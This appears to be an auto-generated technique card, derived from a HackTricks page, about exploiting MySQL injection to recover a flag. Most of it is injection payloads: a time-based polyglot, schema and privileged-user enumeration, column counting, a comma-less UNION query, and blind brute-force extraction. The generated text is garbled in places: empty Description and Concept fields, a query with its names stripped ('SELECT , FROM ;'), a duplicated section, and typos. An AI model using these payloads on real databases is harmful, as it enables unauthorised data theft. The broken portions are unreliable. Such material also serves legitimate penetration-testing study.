# MySQL injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E6E2521EEA66B2F7`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/mysql-injection/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/mysql-injection/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

from https://labs.detectify.com/2013/05/29/the-ultimate-sql-injection-payload/

## Concept

from https://labs.detectify.com/2013/05/29/the-ultimate-sql-injection-payload/

## Objective

Reproduce the documented solution for MySQL injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- All injection
- Flow
- Detect number of columns
- MySQLinjection without COMMAS

## Tools

file

## Phases

### exploitation: All injection

from https://labs.detectify.com/2013/05/29/the-ultimate-sql-injection-payload/

Documented artifact:
SELECT * FROM some_table WHERE double_quotes = "IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1))/*'XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR'|"XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR"*/"

### analysis: Flow

Remember that in "modern" versions of MySQL you can substitute "_information\_schema.tables_" for "_mysql.innodb\_table\_stats_" (This could be useful to bypass WAFs).

Documented artifact:
SELECT table_name FROM information_schema.tables WHERE table_schema=database();#Get name of the tables
SELECT column_name FROM information_schema.columns WHERE table_name=""; #Get name of the columns of the table
SELECT , FROM ; #Get values
SELECT user FROM mysql.user WHERE file_priv='Y'; #Users with file privileges

### analysis: Detect number of columns

Using a simple ORDER

Documented artifact:
order by 1
order by 2
order by 3
...
order by XXX

UniOn SeLect 1
UniOn SeLect 1,2
UniOn SeLect 1,2,3
...

### exploitation: MySQLinjection without COMMAS

Select 2 columns without using any comma (https://security.stackexchange.com/questions/118332/how-make-sql-select-query-without-comma):

Documented artifact:
-1' union select * from (select 1)UT1 JOIN (SELECT table_name FROM mysql.innodb_table_stats)UT2 on 1=1#

### analysis: Retrieving values without the column name

If at some point you know the name of the table but you don't know the name of the columns inside the table, you can try to find how may columns are there executing something like: Supposing there is 2 columns (being the first one the ID) and the other one the flag, you can try to bruteforce the content of the flag trying character by character: More info in https://medium.com/@terjanq/blind-sql-injection-without-an-in-1e14ba1d4952

```bash
# When a True is returned, you have found the number of columns
select (select "", "") = (SELECT * from demo limit 1);     # 2columns
select (select "", "", "") < (SELECT * from demo limit 1); # 3columns
```

### analysis: Retrieving values without the column name (command 2)

If at some point you know the name of the table but you don't know the name of the columns inside the table, you can try to find how may columns are there executing something like: Supposing there is 2 columns (being the first one the ID) and the other one the flag, you can try to bruteforce the content of the flag trying character by character: More info in https://medium.com/@terjanq/blind-sql-injection-without-an-in-1e14ba1d4952

```bash
# When True, you found the correct char and can start ruteforcing the next position
select (select 1, 'flaf') = (SELECT * from demo limit 1);
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/mysql-injection/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/mysql-injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
